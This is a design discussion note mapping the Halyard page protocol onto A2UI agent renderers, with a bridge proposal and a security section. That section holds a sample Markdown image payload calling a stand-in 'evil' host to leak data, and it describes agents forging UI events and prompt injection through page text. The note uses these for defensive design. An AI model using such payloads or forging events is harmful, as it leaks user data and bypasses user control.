# Halyard and A2UI

Status: discussion note. No spec or code change is proposed here.

## Question

A2UI v1.0 (Google, https://a2ui.org/specification/v1.0-a2ui/) is the
nearest active system to Halyard. Agent hosts render it in React, Lit,
Angular, Flutter, SwiftUI and Compose. Two questions:

1. Can a bridge carry Halyard pages to A2UI renderers, so that Halyard
   servers reach agent hosts?
2. What could Halyard borrow from A2UI?

Sources: the v1.0 spec page and the repo README, `specification/` and
`catalogs/` folders. The transport binding pages (A2A, MCP, AG-UI) and the
schemas were not read in full. Field names of the outbound action message
and the capability payload come from a summary and need a check against
the source before any design work.

## The two systems in one paragraph each

**Halyard.** A server sends a page: flat blocks, stand-off markup that
forms a tree, links, actions with scopes, and classes that say which
block offers which action. All logic is on the server. A submit names an
action id and carries per-field version tokens. The server answers with
an outcome: stored or refused, a frame, and navigation. Frames keep a page
fresh over SSE. Caps say which types a client renders. A server falls back
to older types and to the baseline (`entry@1`, `section@1`, `related@1`),
and every client can draw the outline.

**A2UI.** An agent sends messages that build a surface: a flat list of
components linked by id (`children: ["a", "b"]`, one `root`), and a data
model that components bind to by JSON Pointer (`{"@path": "/user/name"}`).
Inputs write to the local data model. Nothing reaches the agent until an
action fires an event with a resolved `context`, and optionally the whole
data model (`sendDataModel`). Catalogs, named by `catalogId`, list the
components and functions a renderer has. Validation runs on the client
with `@checks` and catalog functions such as `required` and `regex`.

The deep difference: Halyard is a document of domain items with actions
on them, and the server owns all state. A2UI is a widget tree with a
client-side data model, and the agent owns the conversation.

## Concept map

Legend: **clean** maps without loss, **lossy** maps with loss, **none**
has no equivalent.

| Halyard | A2UI | Fit | Notes |
|---|---|---|---|
| Page | Surface | clean | One page, one `surfaceId`. `title` becomes a `Text` at the top. `path` and `position` stay in the bridge. |
| Block | Component (often a small subtree) | clean | Block id becomes a component id. A2UI ids follow UAX #31, so ids such as `TKT-1` or `lane:ready` need an escape or a lookup table. |
| `label` | `@accessibility.label` plus a `Text` | clean | |
| `props` of a vocabulary type | Props of a catalog component | lossy | Clean only if the vocabulary is published as an A2UI catalog. Otherwise the bridge sends the baseline (see Bridge). |
| Markup tree (stand-off) | Containers with `children` | lossy | The bridge builds the tree (core 4.3) and emits it as `Column` or `Card`. The tree is kept. Stand-off itself, and `axis`, become layout hints only. |
| Link | none | none | No edges between components. The bridge writes them as text lines, as the outline does. |
| Lens | none | none | A lens draws the whole page. A2UI has no page-level layout type. A catalog component that takes the whole tree could stand in, but then most of the page is props, not components. |
| Decoration | Catalog styling, `Card` | lossy | v1.0 dropped `theme`. Styling defers to the host. |
| Class | none | lossy | A2UI has no shared capability set. The bridge expands each class into buttons on each block. The wire grows, but meaning is kept. |
| Action, scope `page`, `markup`, `block` | `Button` with `action.event` | clean | Event `name` is an opaque handle the bridge maps back to the action id. |
| Action, scope `field` | `Button` next to the field | lossy | Works, but no inline edit affordance in the basic catalog. |
| Gesture `drop`, `drag` | none | lossy | The basic catalog has no drag. The non-gesture twin (core 6.4) is required, so nothing is lost but the gesture. |
| Form | `Modal` with inputs bound to `/forms/<action>/...` | lossy | `text`, `longtext`, `choice`, `multichoice`, `date`, `number`, `boolean` map to `TextField`, `ChoicePicker`, `DateTimeInput`, `CheckBox`. `relation` maps to `ChoicePicker` only for short lists. `file` has no equivalent. |
| Query form (`open` with `form`) | `Button` event, then a new surface | lossy | The bridge builds the query path and fetches the new page. |
| Vocabulary action kind (`permission@1`, ...) | none | none | Only `openUrl` exists. Core 18.3 already says the page must carry the step in baseline types, so the bridge drops these. |
| Submit with `touches` and preconditions | Event with `context` | lossy | A2UI events carry no version tokens. The bridge keeps the tokens and adds them. The renderer never sees them. |
| Outcome `stored` with frame | `updateComponents`, `updateDataModel` | clean | |
| Outcome `refused`, problems | `updateDataModel` on a problems path, shown by a bound `Text` | lossy | A2UI `@checks` are client-side. There is no server-side problem channel, so problems become ordinary content. |
| Navigation (`to`, `intent`, `dismiss`) | New surface, `deleteSurface` | lossy | The agent host decides how surfaces appear. `drill`, `task` and `replace` become hints at best. |
| Side page | A second surface | lossy | |
| Frame `page` | `deleteSurface` then `createSurface`, or a full `updateComponents` | clean | |
| Frame `patch` | `updateComponents` with the changed components | clean | Replace by id is the same model. |
| Frame `edit` | `updateComponents` on the moved items and their parents' `children` | clean | The bridge recomputes the affected containers. |
| Frame `reload`, `gone` | Bridge refetches; `gone` becomes a message and `deleteSurface` | clean | |
| `position`, `base` | none | none | A2UI assumes in-order delivery and has no freshness token. The bridge keeps positions. |
| Match keys, motion | Stable component ids | lossy | A renderer may animate by id. No cross-surface pairing. |
| Caps | Renderer `supportedCatalogIds` | lossy | Caps are per type. A2UI negotiates whole catalogs. A catalog id can stand for a set of Halyard types. |
| Catalog (`GET /catalog`) | Catalog document | clean | Both are the same for every user and carry no user data. |
| Manifest, tolerant reading | Catalog JSON Schema | lossy | A2UI rejects invalid components with `VALIDATION_FAILED`. Halyard reads tolerantly and draws unsupported items. |
| Type fallback, outline | none | none | A2UI has no fallback. A component outside the resolved catalog fails. |
| Problems to developers | `error` message to the agent | clean | A2UI is better here (see Borrow). |

Summary:

- **Clean:** pages to surfaces, blocks to components, page and block
  actions to buttons, frames to update messages.
- **Lossy:** classes, forms, preconditions, problems, navigation, caps.
  The bridge can carry the meaning, but it must keep state.
- **None:** links, lenses, vocabulary action kinds, positions, fallback.
  Links and fallback degrade to the outline. Lenses and vocabulary kinds
  are lost.

## Bridge options

### Option A: Halyard vocabulary as an A2UI catalog

Publish `halyard.json` (and other manifests) as A2UI catalogs: `entry`,
`section` and each vocabulary type become catalog components. The A2UI
agent emits them directly.

This does not work alone. A2UI has no submit with preconditions, no
outcome, no frames and no fallback. An agent that emits Halyard-shaped
components still needs something that speaks Halyard to the server. And
the renderers would need custom components for every type, which defeats
the point of reaching existing renderers.

A small catalog is still useful as a target for Option B. See below.

### Option B: server-side adapter (recommended)

The adapter is a Halyard client that renders to A2UI instead of to
pixels. It sits between a Halyard server and an A2UI renderer:

```text
Halyard server  <-- page, submit, stream (HTTP, SSE) -->  adapter  <-- A2UI messages -->  agent host renderer
```

1. **Caps.** The adapter sends `caps` with the baseline only, or the
   baseline plus types it has a mapping for. The server's type fallback
   (`manifest.md` 6) then does most of the work: the adapter only has to
   map `entry@1`, `section@1`, `related@1`, the core actions and forms.
   It is an outline client with buttons.
2. **Pages.** It builds the tree (core 4.3) and emits one
   `createSurface` with the basic catalog: `section` as `Column` with a
   heading `Text`, `entry` as `Card` with `Text` for label, fields and
   text, and buttons for the block's actions as its class allows. Links
   and warnings become `Text` lines after the tree, as in the outline.
3. **Actions.** Each button carries `action.event` with an opaque `name`,
   such as `a7`. The adapter keeps a table per surface: `a7` means action
   `move`, subject `TKT-1`. A form opens a `Modal` with inputs bound to
   `/forms/a7/<input>`, and its submit button sends those paths in
   `context`.
4. **Submits.** On an event, the adapter looks up the handle, builds the
   Halyard submit (path, position, action, subject, values, preconditions
   from its own copy of the page), and runs the core 7.3 queue.
5. **Outcomes and frames.** It applies frames to its copy of the page,
   then diffs the A2UI tree it last sent and emits `updateComponents` and
   `updateDataModel`. Refused problems go to `/problems/<subject>` and
   show in a bound `Text`.
6. **Navigation.** `to` makes a new surface or replaces the current one,
   as the host allows. Without a host convention, the adapter does not
   list `nav@1` and stays with `open` and `submit`.

Optional: a small `halyard` A2UI catalog with an `Entry` component (label,
fields, text) and a `Section` container gives renderers a better default
than nested `Card` and `Text`. It should stay small enough to implement in
an afternoon per renderer.

Where the adapter runs: inside the Halyard server process (one more
binding next to HTTP), or as a separate service holding a token per user.
The first is simpler and keeps credentials in one place.

What the user loses: lenses (a board becomes a list of sections),
gestures (drop becomes a choice), links as edges, file inputs, vocabulary
action kinds, and Halyard's navigation semantics. What they keep:
everything the outline shows, and every action, because the core requires
non-gesture twins and baseline fallbacks.

## Security implications

The adapter adds a hop and, in agent hosts, a language model may sit next
to it. The rules below would go in the security section of any bridge
spec.

1. **The adapter is a client, not a trusted server.** The Halyard server
   re-checks every submit (core 7.1). This does not change. The adapter
   adds no authority.
2. **Event handles, not ids.** The adapter accepts only handles it issued
   for that surface and user. It never builds a submit from ids or action
   names found in `context`. Unknown handles are dropped and reported.
   Otherwise a renderer, or an agent, could submit any action id with any
   subject; the server would still check, but the adapter would widen
   what is tried.
3. **The agent must not author submits.** In many hosts the agent (an
   LLM) produces the A2UI messages. If the agent sits between the adapter
   and the renderer, it can forge events or change buttons. The adapter
   must emit the surface itself and receive events from the renderer
   directly, or the bridge must treat every event as coming from the
   agent. The safe default: the agent can show a Halyard surface but not
   act through it.
4. **Prompt injection.** Page text is user and server data. When an agent
   reads the surface or the data model, that text enters its prompt. The
   adapter cannot fix this. The host must treat surface content as
   untrusted data.
5. **Markdown.** A2UI `Text` renders simple Markdown. Halyard labels,
   values, `detail` and props are plain text (core 15). The adapter MUST
   escape Markdown in every string it puts into a `Text`, or a label such
   as `![x](https://evil/?leak)` becomes an image request. `longtext`
   Markdown values stay Markdown, without raw HTML, as core 15 says.
6. **`sendDataModel`.** It sends the whole data model with every event.
   The adapter sets it to false and sends only the form paths in
   `context`, so no more data leaves than the submit needs.
7. **Links out.** Halyard `open` paths stay on the server. The adapter
   MUST NOT map them to `openUrl`, which opens any URL in another app.
8. **One user per surface.** The adapter builds frames per user (core
   15). It MUST NOT share a surface, or a diff, across users. Surface ids
   must be unique per renderer lifetime and SHOULD be unguessable.
9. **Credentials.** A separate adapter holds a bearer token per user.
   Running the adapter inside the Halyard server avoids this.
10. **Lost result.** The core 7.3 rule (never resend after an unknown
    result) holds in the adapter. A2UI has no such rule, so a renderer
    retry must not become a second submit. Handles are single use per
    activation for submits with `touches`.

## Ideas Halyard could borrow

Ranked by value for Halyard, highest first.

1. **Declared client-side checks on form inputs.** A2UI `@checks` use
   named rules (`required`, `length`, `regex`, `numeric`, `email`) with a
   message. Halyard has `required` only and waits for `invalid` from the
   server. A small fixed set, such as `min`, `max`, `maxLength` and a
   capped `pattern`, would save a round trip. The server still checks.
   A2UI's regex limits (256 code points, no backreferences, no
   lookbehind) are a good model if `pattern` is added.
2. **Renderer-to-server error reports.** A2UI renderers send `error`
   with a code and a JSON Pointer. Halyard clients only report to a local
   console (core 18.4, 19). An optional report endpoint would surface
   server bugs, such as a type sent outside the caps. It needs a rate
   limit and must not carry user data.
3. **Catalog `instructions` for agents.** A2UI catalogs carry Markdown
   guidance for the model that authors surfaces. Halyard manifests have
   `doc`. If agents ever build Halyard pages, a field aimed at them helps.
4. **Parent and child rules.** `allowedParents` and `allowedChildren` let
   a validator reject a `Tab` outside `Tabs`. A manifest could say that a
   `lane@1` lives only under a `board` group. Today the lens copes.
5. **`userMessage` on events.** A2UI events carry a line of text for the
   chat transcript. A Halyard action could carry an optional `done`
   text, such as "Moved TKT-1 to Done", for screen readers and logs.
   Today the client composes this.
6. **User activation as a function property.** A2UI marks `openUrl` with
   `requiresUserActivation`. Halyard already has the stronger rule for
   all vocabulary kinds (core 6.1.4). Nothing to borrow, but it confirms
   the design.
7. **Accessibility hints.** `@accessibility.live` marks live regions.
   Halyard could let a block or warning say it should be announced when
   a frame changes it.

Ideas not to borrow:

- **A client-side data model with two-way binding.** It makes the client
  hold state the server must later trust. Halyard's per-field tokens and
  server-owned state are the point.
- **Whole-catalog negotiation.** Per-type caps with fallback degrade
  gracefully. Catalog ids fail hard.
- **Strict schema rejection.** Tolerant reading lets a page survive a
  bad optional prop.
- **Templates over arrays.** Halyard pages are already flat lists. A
  template adds a second way to say the same thing.

## Open questions for discussion

1. Is reaching agent hosts a goal for v1, or later? The adapter needs no
   spec change, so it can wait.
2. Should the adapter live in the libraries as a binding, or as a
   separate project?
3. Should Halyard publish a tiny A2UI catalog (`Entry`, `Section`), or
   rely on the basic catalog only?
4. Which of the borrow list is worth a proposal? Client-side checks and
   error reports look strongest.
5. How should an agent act on a Halyard page, if at all? Security rule 3
   says not through the surface. A separate tool interface (MCP tools per
   action) may be the better path for agents that act.
